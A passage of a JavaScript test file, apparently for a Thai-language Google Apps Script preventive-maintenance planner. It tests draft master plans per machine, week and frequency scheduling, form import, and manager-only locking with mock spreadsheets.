  assert.ok(ctx.$("#mpMsg").textContent.includes("ยังไม่ได้ใส่หัวข้อ") && A.getMpd().dirty && A.getMpd().rows[0].task === "ตรวจเกียร์");
  // บันทึกสำเร็จ → ส่งรายการของเครื่องเดียว + state ของทุกเครื่องอัปเดต
  ctx._resp = async () => ({ ok: true });
  calls.length = 0;
  assert.strictEqual(await A.mpSave(), true);
  assert.deepStrictEqual([calls[0][0], calls[0][1], calls[0][2]], ["apiPmDraftSave", 2028, "Cut-Slot 1"]);
  assert.deepStrictEqual(J(calls[0][3][0]), { task: "ตรวจเกียร์", freq: "6 เดือน", start: 10, hours: 2, owner: "ช่างชล" });
  assert.strictEqual(calls[0][3].length, 2);
  assert.ok(!A.getMpd().dirty && ctx.$("#mpSave").disabled);
  assert.deepStrictEqual(J(A.getMpd().all.map((r) => r.machine + ":" + r.task)), ["CS02:x", "Cut-Slot 1:ตรวจเกียร์", "Cut-Slot 1:ล้าง"], "ของเครื่องอื่นอยู่ครบ ของเครื่องนี้ถูกแทน");
  // เพิ่ม/ลบหัวข้อ
  A.mpAdd();
  assert.strictEqual(A.getMpd().rows.length, 3);
  assert.deepStrictEqual(J(A.getMpd().rows[2]), { task: "", freq: "1 เดือน", start: 1, hours: "", owner: "" }, "แถวใหม่: ทุกเดือน W1 (ค่าตั้งต้นที่ใช้บ่อยสุด)");
  assert.ok(focused.length === 1 && A.getMpd().dirty, "เพิ่มแล้วโฟกัสช่องหัวข้อของแถวใหม่");
  A.mpDel(2);
  assert.strictEqual(A.getMpd().rows.length, 2);
  assert.ok(A.getMpd().dirty, "ลบแล้วต้องบันทึกอีกครั้ง");
  await A.mpSave();
  await A.mpSwitch("");
  assert.strictEqual(A.getMpd().rows.length, 0);

  // คัดลอกไปเครื่องอื่น
  await A.mpSwitch("Cut-Slot 1");
  A.openMpCopy();
  const ct = ctx.$("#mpCopyTargets").innerHTML;
  assert.ok(!ct.includes('value="Cut-Slot 1"') && ct.includes('value="CS03"') && ct.includes("(มี 1)"), "ไม่มีเครื่องตัวเองในรายการ · เครื่องที่มีหัวข้อแล้วบอกว่า 'มี'");
  calls.length = 0;
  await A.mpCopy();
  assert.strictEqual(calls.length, 0, "ไม่ได้เลือกเครื่องปลายทาง = ไม่ทำอะไร");
  assert.ok(ctx.$("#mpCopyMsg").textContent.includes("ติ๊กเครื่องปลายทาง"));
  ctx.$("#mpCopyTargets").checked = [{ value: "CS03" }, { value: "CS02" }];
  let sure = false; ctx.confirm = () => sure;
  await A.mpCopy();
  assert.strictEqual(calls.filter((c) => c[0] === "apiPmDraftSave").length, 0, "ทับเครื่องที่มีหัวข้อแล้ว ต้องยืนยันก่อน (ไม่ยืนยัน = ไม่ส่งอะไรเลย)");
  sure = true;
  ctx._resp = async (n, y, m) => { if (n === "apiPmDraftSave" && m === "CS02") throw new Error("ไม่พบเครื่องจักร"); return n === "apiPmDraftGet" ? draftResp : { ok: true }; };
  calls.length = 0;
  await A.mpCopy();
  const saves = calls.filter((c) => c[0] === "apiPmDraftSave");
  assert.deepStrictEqual(J(saves.map((c) => c[2])), ["CS03", "CS02"], "ไล่ทีละเครื่อง");
  assert.strictEqual(saves[0][3].length, 2, "ส่งหัวข้อทั้งชุดของเครื่องต้นแบบ");
  assert.ok(ctx.$("#mpCopyMsg").textContent.includes("คัดลอกได้ 1 จาก 2") && ctx.$("#mpCopyMsg").textContent.includes("CS02"), "ล้มกลางทางต้องบอกว่าถึงเครื่องไหน");

  // ตั้งต้นจากแผนปีก่อน
  ctx._resp = async (n) => (n === "apiPmDraftSeedLast" ? { ok: true, seeded: 7 } : draftResp);
  calls.length = 0;
  await A.loadPmDraft();
  sure = false; await A.mpSeed();
  assert.strictEqual(calls.filter((c) => c[0] === "apiPmDraftSeedLast").length, 0, "ร่างมีของอยู่ → ถามก่อนทับ ไม่ยืนยัน = ไม่ทับ");
  sure = true; await A.mpSeed();
  const sc = calls.find((c) => c[0] === "apiPmDraftSeedLast");
  assert.deepStrictEqual([sc[1], sc[2]], [2028, true], "ส่งธง replace เมื่อร่างไม่ว่าง");

  // สร้างร่างจากชีตแผน PM (ปุ่ม "สร้างร่างจากชีตแผน PM" ต้องไม่กางแล้วล็อกเลยอีก)
  ctx._resp = async (n) => (n === "apiPmDraftSeedSheet" ? { ok: true, seeded: 9, skipped: ["A · ก", "B · ข", "C · ค", "D · ง"], warnings: [] } : draftResp);
  calls.length = 0;
  await A.loadPmDraft();
  sure = false; await A.mpSeedSheet();
  assert.strictEqual(calls.filter((c) => c[0] === "apiPmDraftSeedSheet").length, 0, "ร่างมีของอยู่ → ถามก่อนทับ ไม่ยืนยัน = ไม่ทับ");
  sure = true; calls.length = 0; await A.mpSeedSheet();
  const ssc = calls.find((c) => c[0] === "apiPmDraftSeedSheet");
  assert.deepStrictEqual([ssc[1], ssc[2]], [2028, true], "ส่งปี + ธง replace เมื่อร่างไม่ว่าง");
  assert.ok(calls.some((c) => c[0] === "apiPmDraftGet") && !calls.some((c) => /Lock|Preview|Publish/.test(c[0])), "โหลดร่างกลับมาแสดงในตัวแก้ · ไม่ล็อก ไม่เรียกตัวอย่าง");
  assert.ok(toasts[toasts.length - 1][0].includes("9") && /ข้าม 4 งาน/.test(ctx.$("#mpMsg").textContent) && /D · ง/.test(ctx.$("#mpMsg").textContent) === false, "บอกจำนวนหัวข้อ · งานที่ข้ามแสดงสามรายการแรก");
  assert.ok(app.includes('$("#pmMBuildBtn").addEventListener("click", mpSeedSheet)'), "ปุ่มสร้างอัตโนมัติต้องไปทางร่าง ไม่ใช่กางแล้วล็อก");
  ctx._resp = async (n) => { if (n === "apiPmDraftSeedSheet") throw new Error("ปีนี้ล็อกแล้ว"); return draftResp; };
  await A.mpSeedSheet();
  assert.strictEqual(ctx.$("#mpMsg").textContent, "ปีนี้ล็อกแล้ว", "error แสดงที่ช่องข้อความของตัวแก้");

  // ตรวจและส่งเข้าปฏิทิน
  const PR = { ok: true, year: 2028, committed: false, count: 16, adopted: 1, added: 15, outside: 3, unmatched: [], errors: [] };
  await A.loadPmDraft();
  await A.mpSwitch("Cut-Slot 1"); A.mpEdit(0, "task", "แก้ก่อนส่ง");
  ctx._resp = async (n, y, c) => (n === "apiPmDraftPublish" ? Object.assign({}, PR, { committed: !!c }) : { ok: true });
  calls.length = 0;
  await A.openMpPublish();
  assert.deepStrictEqual(J(calls.map((c) => c[0])), ["apiPmDraftSave", "apiPmDraftPublish"], "ส่งเข้าปฏิทิน: บันทึกที่ค้างก่อนเสมอ แล้วค่อยตรวจ");
  assert.deepStrictEqual([calls[1][1], calls[1][2]], [2028, false]);
  assert.strictEqual(A.getKind(), "draft");
  assert.ok(ctx.$("#pmMBuildBody").innerHTML.includes("<b>16</b>") && ctx.$("#pmMBuildBody").innerHTML.includes("นอกแผนแม่บท"), "ตัวอย่าง: จำนวนครั้ง + เตือนรายการนอกแผน");
  assert.ok(!ctx.$("#pmMBuildGo").cls.has("hidden"), "ผู้จัดการ + ไม่มีปัญหา → มีปุ่มล็อก");
  ctx._resp = async (n) => (n === "apiPmDraftPublish" ? Object.assign({}, PR, { unmatched: ["ผี"] }) : { ok: true });
  await A.openMpPublish();
  assert.ok(ctx.$("#pmMBuildGo").cls.has("hidden") && ctx.$("#pmMBuildBody").innerHTML.includes("ผี"), "เครื่องไม่ตรงทะเบียนในร่าง → ห้ามล็อก");
  ctx.pmCal = { canApprove: false, lockedYears: [] };
  ctx._resp = async (n) => (n === "apiPmDraftPublish" ? PR : { ok: true });
  await A.openMpPublish();
  assert.ok(ctx.$("#pmMBuildGo").cls.has("hidden") && ctx.$("#pmMBuildBody").innerHTML.includes("ผู้จัดการเป็นคนกดล็อก"), "หัวหน้างานดูตัวอย่างได้ ล็อกไม่ได้");
  ctx.pmCal = { canApprove: true, lockedYears: [] };
  ctx._resp = async (n) => (n === "apiPmDraftPublish" ? { ok: true, count: 16, committed: true } : D27);
  calls.length = 0;
  await A.lockPmMaster();
  assert.deepStrictEqual([calls[0][0], calls[0][1], calls[0][2]], ["apiPmDraftPublish", 2028, true], "หน้าต่างเดียวกัน: ที่มาเป็นร่าง → ล็อกผ่านร่าง");
  assert.ok(ctx.$("#pmMBuildModal").cls.has("hidden") && toasts[toasts.length - 1][0].includes("16"));
  ctx._resp = async (n) => (n === "apiPmMasterPreview" ? { ok: true, year: 2028, locked: null, adopt: 0, add: 8, count: 8, hours: 0, plans: 1, skipped: [], warnings: [] } : { ok: true, count: 8 });
  await A.openPmMBuild();                                                       /* เปิดทางเดิม (ชีตแผน PM) → ล็อกต้องไปทางเดิม */
  assert.strictEqual(A.getKind(), "sheet");
  calls.length = 0;
  await A.lockPmMaster();
  assert.strictEqual(calls[0][0], "apiPmMasterLock", "ที่มาเป็นชีตแผน PM → ล็อกทางเดิม");
})());


/* ═══ แผนแม่บทแบบฟอร์ม FM-MT-02: สัปดาห์ W1-W4 · ความถี่ตามสี · นำเข้าจากฟอร์ม ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const H = gas.PMCAL_HEAD, at = (h) => H.indexOf(h);
  const dstr = (d) => { const p = (n) => String(n).padStart(2, "0"); return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`; };
  const day = (v) => (v ? dstr(new Date(v)) : "");
  const J = (x) => JSON.parse(JSON.stringify(x));
  const D = (s) => { const p = s.split("-"); return new Date(+p[0], +p[1] - 1, +p[2]); };
  const mkSheet = (head, rows) => {
    const data = [head.slice()].concat(rows.map((r) => r.slice()));
    const sheet = {
      data, getLastRow: () => data.length, getLastColumn: () => data[0].length,
      getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }),
      getRange: (r, c, nr, nc) => ({
        getValues: () => data.slice(r - 1, r - 1 + (nr || 1)).map((row) => row.slice(c - 1, c - 1 + (nc || 1))),
        setValues(vs) { vs.forEach((row, i) => { data[r - 1 + i] = data[r - 1 + i] || []; row.forEach((v, j) => { data[r - 1 + i][c - 1 + j] = v; }); }); return this; },
        setValue(v) { data[r - 1][c - 1] = v; return this; },
        setFontWeight() { return this; }, setBackground() { return this; },
      }),
    };
    return sheet;
  };
  const USERS = { lead: { name: "หัวหน้าเอ", role: "LEAD" }, boss: { name: "ผู้จัดการบี", role: "ADMIN" } };
  let hol = {}, sat = "ไม่", planRows = [], audits = [], cal, ms;
  Object.assign(gas, {
    Logger: { log: () => {} }, canonical_: (v) => String(v || "").trim(),
    Session: { getScriptTimeZone: () => "Asia/Bangkok" },
    Utilities: { formatDate: (d, tz, f) => (f === "yyyy-MM-dd HH:mm" ? dstr(d) + " 00:00" : dstr(d)), formatString: (f, y, m) => `${y}-${String(m).padStart(2, "0")}` },
    SpreadsheetApp: { flush: () => {} }, LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    cfg_: (k, d) => (k === "ทำงานวันเสาร์" ? sat : d), clearCache: () => {}, holidaysOfMonth_: () => hol,
    assertKnownMachine_: (m) => { if (!/^M\d$/.test(String(m).trim())) throw new Error("ไม่พบเครื่อง"); return String(m).trim(); },
    writeAudit_: (a) => audits.push(a), readSheet_: () => planRows,
    requireAuth_: (tk, min) => { const u = USERS[tk]; if (min && (gas.RANK[u.role] || 0) < (gas.RANK[min] || 0)) throw new Error("บัญชีนี้ไม่มีสิทธิ์ทำรายการนี้"); return u; },
  });
  const row = (o) => H.map((h) => (o[h] !== undefined ? o[h] : ""));
  const setup = (rows) => { cal = mkSheet(H, rows); ms = mkSheet(gas.PMMASTER_HEAD, []); audits = []; gas.pmCalSheet_ = () => cal; gas.pmMasterSheet_ = () => ms; };

  // ── ความถี่ตามสี ──
  const F = gas.pmFreqOfDays_;
  assert.deepStrictEqual([7, 10, 11, 14, 21, 22, 30, 45, 90, 135, 180, 270, 365, 800, 0].map(F),
    ["1 สัปดาห์", "1 สัปดาห์", "2 สัปดาห์", "2 สัปดาห์", "2 สัปดาห์", "1 เดือน", "1 เดือน", "1 เดือน", "3 เดือน", "3 เดือน", "6 เดือน", "6 เดือน", "1 ปี", "1 ปี", ""]);
  assert.strictEqual(gas.pmGuessFreq_(["2026-01-01", "2026-04-01", "2026-07-01"]), "3 เดือน", "เดาจากระยะห่างกลาง");
  assert.strictEqual(gas.pmGuessFreq_(["2026-01-01"]), "", "จุดเดียวเดาไม่ได้ ห้ามมั่ว");

  // ── สัปดาห์: W1=1-7 · W2=8-14 · W3=15-21 · W4=22-สิ้นเดือน ──
  const E = gas.pmWeekEnd_;
  assert.deepStrictEqual(["2026-01-01", "2026-01-07", "2026-01-08", "2026-01-14", "2026-01-15", "2026-01-21", "2026-01-22", "2026-01-31", "2026-02-28", "2024-02-29"].map(E),
    ["2026-01-07", "2026-01-07", "2026-01-14", "2026-01-14", "2026-01-21", "2026-01-21", "2026-01-31", "2026-01-31", "2026-02-28", "2024-02-29"], "W4 ลากไปถึงสิ้นเดือน (รวม 29 ก.พ.)");
  const W = (y, m, w) => dstr(gas.pmWeekDate_(y, m, w));
  assert.strictEqual(W(2026, 1, 1), "2026-01-01", "ไม่มีวันหยุดในชีต → 1 ม.ค. 2026 (พฤหัส) เป็นวันทำงาน");
  hol = { "2026-01-01": { name: "ปีใหม่" } };
  assert.strictEqual(W(2026, 1, 1), "2026-01-02", "ข้ามวันหยุด");
  hol = {};
  assert.strictEqual(W(2026, 3, 1), "2026-03-02", "1 มี.ค. 2026 เป็นวันอาทิตย์ → จันทร์");
  assert.strictEqual(W(2026, 8, 1), "2026-08-03", "1 ส.ค. 2026 เป็นเสาร์ — โรงงานไม่ทำเสาร์ → จันทร์ 3");
  sat = "ใช่"; assert.strictEqual(W(2026, 8, 1), "2026-08-01", "ตั้งทำงานวันเสาร์ → เสาร์ก็นับ"); sat = "ไม่";
  assert.strictEqual(W(2026, 2, 4), "2026-02-23", "W4 ก.พ. เริ่ม 22 (อาทิตย์) → 23");
  hol = { "2026-01-01": 1, "2026-01-02": 1, "2026-01-05": 1, "2026-01-06": 1, "2026-01-07": 1 };
  assert.strictEqual(W(2026, 1, 1), "2026-01-01", "ทั้งสัปดาห์ไม่มีวันทำงานเลย → ใช้วันแรกของช่วง ไม่หลุดไปเดือนอื่น");
  hol = {};

  // ── นำเข้าจากฟอร์ม ──
  const seed = () => [
    row({ "รหัส": "PM-1", "เครื่องจักร": "M1", "งาน PM": "ตรวจไฟ", "วันที่วางแผน": D("2026-02-04"), "สถานะ": "เสร็จแล้ว", "วันที่ทำจริง": D("2026-02-04") }),
    row({ "รหัส": "PM-2", "เครื่องจักร": "M3", "งาน PM": "งานอื่น", "วันที่วางแผน": D("2026-05-05"), "สถานะ": "วางแผนไว้" }),
  ];
  const ROWS = [
    { machine: "M1", task: "ตรวจไฟ", freq: "1 เดือน", weeks: [1, 5, 9] },
    { machine: "M1", task: "ตรวจไฟ", freq: "3 เดือน", weeks: [1, 13] },
  ];
  const BAD = ROWS.concat([
    { machine: "ผี", task: "ก", freq: "1 เดือน", weeks: [1] },
    { machine: "M2", task: "ข", freq: "1 ปี", weeks: [49] },
    { machine: "M2", task: "ค", freq: "ทุกวัน", weeks: [1] },
    { machine: "M2", task: "ง", freq: "1 ปี", weeks: [] },
    { machine: "M2", task: "", freq: "1 ปี", weeks: [1] },
    { machine: "M1", task: "ตรวจไฟ", freq: "1 เดือน", weeks: [2] },
    { machine: "M2", task: "จ", freq: "1 ปี", weeks: [1.5] },
  ]);
  setup(seed());
  const pv = gas.apiPmMasterImport("lead", 2026, BAD, false);
  assert.deepStrictEqual([pv.count, pv.adopted, pv.added, pv.outside], [5, 1, 4, 1], "5 ครั้ง: รับรอง PM-1 ที่ทำไปแล้ว 1 · สร้างใหม่ 4 · มีของนอกแผน 1 (PM-2)");
  assert.deepStrictEqual(J(pv.unmatched), ["ผี"], "ชื่อเครื่องไม่ตรงทะเบียนต้องบอก ไม่ข้ามเงียบ");
  assert.deepStrictEqual(J(pv.errors.map((e) => e.row)), [4, 5, 6, 7, 8, 9], "แถวผิดบอกเลขแถวของผู้ใช้ (นับจาก 1 ไม่นับหัว)");
  assert.ok(/1-48/.test(pv.errors[0].message) && /ความถี่/.test(pv.errors[1].message) && /ไม่มีสัปดาห์/.test(pv.errors[2].message) && /ชื่องาน/.test(pv.errors[3].message) && /ซ้ำ/.test(pv.errors[4].message));
  assert.strictEqual(cal.data.length, 3, "ดูตัวอย่างห้ามเขียนอะไร");
  assert.strictEqual(ms.data.length, 1);
  assert.throws(() => gas.apiPmMasterImport("lead", 2026, ROWS, true), /ไม่มีสิทธิ์/, "หัวหน้างานล็อกไม่ได้");
  assert.throws(() => gas.apiPmMasterImport("boss", 2026, BAD, true), /แก้ให้หมดก่อนล็อก/, "ยังมีของผิดอยู่ห้ามล็อก");
  assert.strictEqual(cal.data.length, 3, "ล็อกไม่ผ่านต้องไม่เขียนครึ่ง ๆ กลาง ๆ");
  assert.strictEqual(ms.data.length, 1);
  assert.throws(() => gas.apiPmMasterImport("lead", 2026, [], false), /ไม่มีแถว/);
  assert.throws(() => gas.apiPmMasterImport("lead", 2026, Array(601).fill(ROWS[0]), false), /ไม่เกิน 600/);

  const ok = gas.apiPmMasterImport("boss", 2026, ROWS, true);
  assert.deepStrictEqual([ok.committed, ok.count, ok.adopted, ok.added], [true, 5, 1, 4]);
  const byId = (id) => cal.data.find((r, i) => i && r[at("รหัส")] === id);
  assert.strictEqual(day(byId("PM-1")[at("วันที่ตามแผนแม่บท")]), "2026-02-04", "รับรองแถวเดิม วันแม่บท = วันวางแผนเดิม");
  assert.strictEqual(byId("PM-1")[at("ความถี่แผนแม่บท")], "1 เดือน");
  assert.strictEqual(byId("PM-1")[at("สถานะ")], "เสร็จแล้ว", "ประวัติที่ทำไปแล้วต้องไม่ถูกแตะ");
  assert.strictEqual(byId("PM-2")[at("วันที่ตามแผนแม่บท")], "", "ของนอกแผนต้องไม่ถูกรับรอง");
  const mk = cal.data.slice(1).filter((r) => r[at("วันที่ตามแผนแม่บท")]).map((r) => day(r[at("วันที่ตามแผนแม่บท")]) + "/" + r[at("ความถี่แผนแม่บท")]).sort();
  assert.deepStrictEqual(mk, ["2026-01-01/1 เดือน", "2026-01-01/3 เดือน", "2026-02-04/1 เดือน", "2026-03-02/1 เดือน", "2026-04-01/3 เดือน"], "งานเดียวกันสองความถี่ในสัปดาห์เดียวกัน = สองครั้ง · ม.ค. W1 ทั้งคู่");
  assert.ok(cal.data.slice(1).filter((r) => r[at("วันที่ตามแผนแม่บท")] && r[at("รหัส")] !== "PM-1").every((r) => day(r[at("วันที่วางแผน")]) === day(r[at("วันที่ตามแผนแม่บท")]) && r[at("สถานะ")] === "วางแผนไว้"), "แถวใหม่: วันวางแผน = วันแม่บท · สถานะวางแผนไว้");
  assert.deepStrictEqual(J(ms.data[1]).slice(0, 1).concat(ms.data[1][2], ms.data[1][3]), [2026, "ผู้จัดการบี", 5]);
  assert.ok(audits.some((a) => /นำเข้าแผนแม่บท PM ปี 2026/.test(a)));
  assert.throws(() => gas.apiPmMasterImport("boss", 2026, ROWS, true), /ล็อกไปแล้ว/);
  assert.throws(() => gas.apiPmMasterImport("lead", 2026, ROWS, false), /ล็อกไปแล้ว/, "ปีที่ล็อกแล้วดูตัวอย่างก็ไม่ได้ จะได้ไม่เข้าใจผิดว่าแก้ได้");

  // ── หน้าออดิท: งานเดียวกันต่างความถี่ไม่ถูกรวม · ทันภายในสัปดาห์แม่บทนับว่าทัน ──
  const setCell = (rowArr, h, v) => { rowArr[at(h)] = v; };
  const jan1 = cal.data.slice(1).filter((r) => day(r[at("วันที่ตามแผนแม่บท")]) === "2026-01-01");
  const m1 = jan1.find((r) => r[at("ความถี่แผนแม่บท")] === "1 เดือน");
  setCell(m1, "สถานะ", "เสร็จแล้ว"); setCell(m1, "วันที่ทำจริง", D("2026-01-06"));   // ช้ากว่าวันแม่บท 1 ม.ค. แต่ยังอยู่ใน W1 (ถึง 7 ม.ค.)
  const au = gas.apiPmMaster("lead", 2026);
  assert.strictEqual(au.items.length, 5, "5 ครั้ง ไม่ถูกรวมเพราะงานซ้ำชื่อ");
  const it = (d, f) => au.items.find((x) => x.master === d && x.freq === f);
  assert.deepStrictEqual([it("2026-01-01", "1 เดือน").due, it("2026-03-02", "1 เดือน").due, it("2026-04-01", "3 เดือน").due], ["2026-01-07", "2026-03-07", "2026-04-07"]);
  assert.strictEqual(it("2026-01-01", "3 เดือน").status, "วางแผนไว้");
  assert.strictEqual(au.summary.onMaster, 2, "ทำ 6 ม.ค. (W1 ของ 1 ม.ค.) นับว่าทัน + PM-1 ทำ 4 ก.พ. ตรงสัปดาห์");
  assert.strictEqual(au.summary.rate, 40);
  assert.strictEqual(au.summary.extra, 1, "PM-2 นอกแผน");
  // ทำเลยสัปดาห์ = ไม่ทัน
  setCell(m1, "วันที่ทำจริง", D("2026-01-08"));
  assert.strictEqual(gas.apiPmMaster("lead", 2026).summary.onMaster, 1, "ทำ 8 ม.ค. เลยสัปดาห์ W1 แล้ว = ไม่ทัน");

  // ── แผนแม่บทที่กางจากรอบ (วัน) ก็ได้ป้ายความถี่ ──
  setup([]);
  planRows = [{ "เครื่องจักร": "M1", "งาน PM": "ตรวจ", "รอบ (วัน)": 90, "ทำครั้งล่าสุด": D("2026-10-01"), "ผู้รับผิดชอบ": "", "ใช้งาน": "ใช่" }];
  const bb = gas.pmMasterBuild_(2027);
  assert.ok(bb.add.length >= 3 && bb.add.every((r) => r[at("ความถี่แผนแม่บท")] === "3 เดือน"));
  // ครั้งชดเชยสืบความถี่มาด้วย
  setup([row({ "รหัส": "PM-1", "เครื่องจักร": "M1", "งาน PM": "ตรวจ", "วันที่วางแผน": D("2027-03-30"), "สถานะ": "วางแผนไว้", "วันที่ตามแผนแม่บท": D("2027-03-30"), "ความถี่แผนแม่บท": "3 เดือน", "ชั่วโมงที่วางแผน": 4 })]);
  const mv = gas.apiPmReschedule("boss", "PM-1", "2027-04-10", "x");
  assert.strictEqual(cal.data.find((r, i) => i && r[at("รหัส")] === mv.newId)[at("ความถี่แผนแม่บท")], "3 เดือน");
}


/* ═══ ร่างแผนแม่บท: เลือกเครื่อง → หัวข้อ + ความถี่ + สัปดาห์เริ่ม → ส่งเข้าปฏิทิน (ล็อก) ═══ */
{
  const RD = Date, now = new RD(2026, 10, 18);
  class FD extends RD { constructor(...a) { if (a.length) super(...a); else super(now.getTime()); } static now() { return now.getTime(); } }
  const gas = { Date: FD };
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const H = gas.PMCAL_HEAD, at = (h) => H.indexOf(h), DH = gas.PMDRAFT_HEAD;
  const J = (x) => JSON.parse(JSON.stringify(x));
  const p2 = (n) => String(n).padStart(2, "0");
  const dstr = (d) => `${d.getFullYear()}-${p2(d.getMonth() + 1)}-${p2(d.getDate())}`;
  const day = (v) => (v ? dstr(new RD(v)) : "");
  const D = (s) => { const p = s.split("-"); return new RD(+p[0], +p[1] - 1, +p[2]); };
  const mkSheet = (head, rows) => {
    const data = [head.slice()].concat(rows.map((r) => r.slice()));
    const sheet = {
      data, getLastRow: () => data.length, getLastColumn: () => data[0].length,
      getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }),
      deleteRow: (n) => { data.splice(n - 1, 1); },
      getRange: (r, c, nr, nc) => ({
        getValues: () => data.slice(r - 1, r - 1 + (nr || 1)).map((row) => row.slice(c - 1, c - 1 + (nc || 1))),
        setValue(v) { data[r - 1][c - 1] = v; return this; },
        setValues(vs) { vs.forEach((row, i) => { data[r - 1 + i] = data[r - 1 + i] || []; row.forEach((v, j) => { data[r - 1 + i][c - 1 + j] = v; }); }); return this; },
        setFontWeight() { return this; }, setBackground() { return this; },
      }),
    };
    return sheet;
  };
  const USERS = { tech: { name: "ช่าง", role: "TECH" }, lead: { name: "หัวหน้าเอ", role: "LEAD" }, boss: { name: "ผู้จัดการบี", role: "ADMIN" } };
  let locks = {}, planRows = [], audits = [], cal, ms, draft;
  Object.assign(gas, {
    Logger: { log: () => {} }, canonical_: (v) => String(v || "").trim(),
    Session: { getScriptTimeZone: () => "Asia/Bangkok" },
    Utilities: { formatDate: (d, tz, f) => dstr(d), formatString: (f, y, m) => `${y}-${p2(m)}` },
    SpreadsheetApp: { flush: () => {} }, LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    cfg_: (k, d) => d, clearCache: () => {}, holidaysOfMonth_: () => ({}),
    assertKnownMachine_: (m) => { if (!/^M\d$/.test(String(m).trim())) throw new Error('ไม่พบเครื่องจักร "' + m + '"'); return String(m).trim(); },
    writeAudit_: (a, t) => audits.push(a + " | " + t), readSheet_: () => planRows,
    requireAuth_: (tk, min) => { const u = USERS[tk]; if (!u) throw new Error("ต้องเข้าสู่ระบบก่อน"); if (min && (gas.RANK[u.role] || 0) < (gas.RANK[min] || 0)) throw new Error("บัญชีนี้ไม่มีสิทธิ์ทำรายการนี้"); return u; },
    pmLockedYears_: () => locks,
  });
  const row = (o) => H.map((h) => (o[h] !== undefined ? o[h] : ""));
  const setup = (calRows, draftRows) => {
    cal = mkSheet(H, calRows || []); ms = mkSheet(gas.PMMASTER_HEAD, []); draft = mkSheet(DH, draftRows || []);
    audits = []; locks = {};
    gas.pmCalSheet_ = () => cal; gas.pmMasterSheet_ = () => ms; gas.pmDraftSheet_ = () => draft;
  };
  const it = (task, freq, start, extra) => Object.assign({ task, freq, start, hours: 2, owner: "ช่างชล" }, extra || {});

  // ── สัปดาห์จากความถี่ + ช่องเริ่ม (ตรงรูปแบบในฟอร์ม FM-MT-02) ──
  const W = (f, s) => J(gas.pmDraftWeeks_(f, s));
  assert.deepStrictEqual(W("1 เดือน", 1), [1, 5, 9, 13, 17, 21, 25, 29, 33, 37, 41, 45], "ทุกเดือน W1");
  assert.deepStrictEqual(W("1 เดือน", 3), [3, 7, 11, 15, 19, 23, 27, 31, 35, 39, 43, 47], "ทุกเดือน W3");
  assert.deepStrictEqual(W("3 เดือน", 1), [1, 13, 25, 37]);
  assert.deepStrictEqual(W("3 เดือน", 25), [25, 37], "เริ่มกลางปีได้ครึ่งปีหลัง");
  assert.deepStrictEqual(W("6 เดือน", 1), [1, 25]);
  assert.deepStrictEqual(W("1 ปี", 10), [10]);
  assert.strictEqual(W("2 สัปดาห์", 1).length, 24);
  assert.deepStrictEqual(W("2 สัปดาห์", 2).slice(0, 3), [2, 4, 6]);
  assert.strictEqual(W("1 สัปดาห์", 1).length, 48);
  assert.deepStrictEqual(W("1 สัปดาห์", 48), [48]);
  assert.throws(() => gas.pmDraftWeeks_("ทุกวัน", 1), /ความถี่/);
  [0, 49, "x", ""].forEach((s) => assert.throws(() => gas.pmDraftWeeks_("1 เดือน", s), /1-48/));

  // ── บันทึกทีละเครื่อง ──
  setup();
  assert.throws(() => gas.apiPmDraftSave("tech", 2027, "M1", [it("ตรวจ", "1 เดือน", 1)]), /ไม่มีสิทธิ์/, "ช่างตั้งแผนแม่บทไม่ได้");
  assert.throws(() => gas.apiPmDraftSave("lead", 2027, "ผี", [it("ตรวจ", "1 เดือน", 1)]), /ไม่พบเครื่องจักร/);
  const bad = (items, re) => assert.throws(() => gas.apiPmDraftSave("lead", 2027, "M1", items), re);
  bad([it("", "1 เดือน", 1)], /แถวที่ 1: ยังไม่ได้ใส่หัวข้อ/);
  bad([it("   ", "1 เดือน", 1)], /ยังไม่ได้ใส่หัวข้อ/);
  bad([it("ก".repeat(121), "1 เดือน", 1)], /ยาวเกิน 120/);
  bad([it("ตรวจ", "ทุกวัน", 1)], /ความถี่/);
  bad([it("ตรวจ", "1 เดือน", 0)], /1-48/);
  bad([it("ตรวจ", "1 เดือน", 49)], /1-48/);
  bad([it("ตรวจ", "1 เดือน", 1, { hours: -1 })], /ชั่วโมง/);
  bad([it("ตรวจ", "1 เดือน", 1, { hours: "abc" })], /ชั่วโมง/);
  bad([it("ตรวจ", "1 เดือน", 1), it("  ตรวจ ", "1 เดือน", 5)], /แถวที่ 2: หัวข้อ "ตรวจ".*ซ้ำ/);
  assert.strictEqual(draft.data.length, 1, "ผิดต้องไม่เขียนอะไรลงชีต");
  assert.throws(() => gas.apiPmDraftSave("lead", 2027, "M1", Array(101).fill(it("ก", "1 เดือน", 1))), /ไม่เกิน 100/);
  const sv = gas.apiPmDraftSave("lead", 2027, "M1", [it("ตรวจเกียร์", "3 เดือน", 1), it("  อัดจารบี  แบริ่ง ", "2 สัปดาห์", 2, { hours: "", owner: "" }), it("ตรวจเกียร์", "1 ปี", 10)]);
  assert.deepStrictEqual(J(sv), { ok: true, saved: 3, replaced: 0 }, "งานเดียวกันต่างความถี่ได้ (ตรวจประจำ + ตรวจใหญ่ปีละครั้ง)");
  assert.deepStrictEqual(J(draft.data.slice(1)), [[2027, "M1", "ตรวจเกียร์", "3 เดือน", 1, "ช่างชล", 2], [2027, "M1", "อัดจารบี แบริ่ง", "2 สัปดาห์", 2, "", 0], [2027, "M1", "ตรวจเกียร์", "1 ปี", 10, "ช่างชล", 2]], "ล้างช่องว่างซ้อน · ชั่วโมงว่าง = 0");
  gas.apiPmDraftSave("lead", 2027, "M2", [it("ล้าง", "1 เดือน", 1)]);
  gas.apiPmDraftSave("lead", 2026, "M1", [it("ปีเก่า", "1 ปี", 1)]);
  const rs = gas.apiPmDraftSave("lead", 2027, "M1", [it("เหลืองานเดียว", "6 เดือน", 1)]);
  assert.deepStrictEqual([rs.saved, rs.replaced], [1, 3], "ทับเฉพาะเครื่องนี้ ปีนี้");
  const left = J(draft.data.slice(1)).map((r) => r[0] + "/" + r[1] + "/" + r[2]).sort();
